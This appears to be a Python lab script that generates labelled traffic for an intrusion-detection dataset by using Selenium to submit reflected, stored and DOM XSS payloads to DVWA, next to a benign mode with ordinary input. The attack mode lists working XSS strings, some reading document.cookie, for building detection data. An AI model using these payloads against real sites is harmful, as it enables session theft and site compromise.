#!/usr/bin/env python3
"""CIC-IDS2017 #90 lab: XSS against DVWA through Selenium (lab host only).
attack : reflected (xss_r, GET name=), stored (xss_s, POST guestbook) and DOM (xss_d, GET default=) payloads, typed in the forms
         or put in the URL the way a Selenium framework does, with case, tag and handler variants and one double-encoded try
benign : the same pages with ordinary input, including '<', '&', quotes and the words script, javascript, onload
"""
import os, sys, time
sys.path.insert(0, "/lab")
from dvwa_selenium import Dvwa

MODE = os.environ.get("MODE", "attack")
time.sleep(2)
b = Dvwa()
b.setup()
if MODE == "attack":
    for p in ["<script>alert('XSS')</script>", "<ScRiPt>alert(document.cookie)</sCrIpT>", "<img src=x onerror=alert(1)>",
              "<svg/onload=alert(1)>", "\"><script>alert(String.fromCharCode(88,83,83))</script>",
              "<iframe src=javascript:alert(1)>", "<body onload=alert('xss')>", "<a href=\"javascript:alert(1)\">click</a>"]:
        b.go("/vulnerabilities/xss_r/"); b.fill("name", p); b.submit("name"); time.sleep(1)
    # stored: DVWA limits txtName to 10 and mtxMessage to 50 characters in the form
    for name, msg in [("eve", "<script>alert('stored')</script>"), ("eve", "<img src=x onerror=alert(2)>"),
                      ("<b>eve</b>", "<svg onload=alert(document.domain)>"), ("eve", "<body onload=alert(3)>")]:
        b.go("/vulnerabilities/xss_s/"); b.fill("txtName", name); b.fill("mtxMessage", msg); b.click("btnSign"); time.sleep(1)
    # DOM: the payload rides in the query string of xss_d
    for q in ["English<script>alert(document.cookie)</script>", "<img src=x onerror=alert(4)>",
              "</option></select><svg onload=alert(5)>"]:
        b.go("/vulnerabilities/xss_d/?default=" + q); time.sleep(1)
    # double-encoded try in the reflected page URL
    b.go("/vulnerabilities/xss_r/?name=%253Cscript%253Ealert(6)%253C%252Fscript%253E"); time.sleep(1)
elif MODE == "benign":
    for p in ["Alice", "O'Brien", "Tom & Jerry", "I <3 this lab", "javascript tutorial", "x < y > z"]:
        b.go("/vulnerabilities/xss_r/"); b.fill("name", p); b.submit("name"); time.sleep(2)
    for name, msg in [("Bob", "Nice lab, thanks for the guide"), ("Carol", "The onload event fires when a page loads"),
                      ("Dan", "Learned why script tags matter; 2 < 3"), ("Erin", "\"Quoted\" text & more")]:
        b.go("/vulnerabilities/xss_s/"); b.fill("txtName", name); b.fill("mtxMessage", msg); b.click("btnSign"); time.sleep(2)
    for lang in ["English", "French", "Spanish", "German"]:
        b.go("/vulnerabilities/xss_d/?default=" + lang); time.sleep(2)
    b.go("/instructions.php"); b.go("/about.php")
else:
    b.quit(); sys.exit("unknown mode " + MODE)
b.quit()
print("done", MODE)
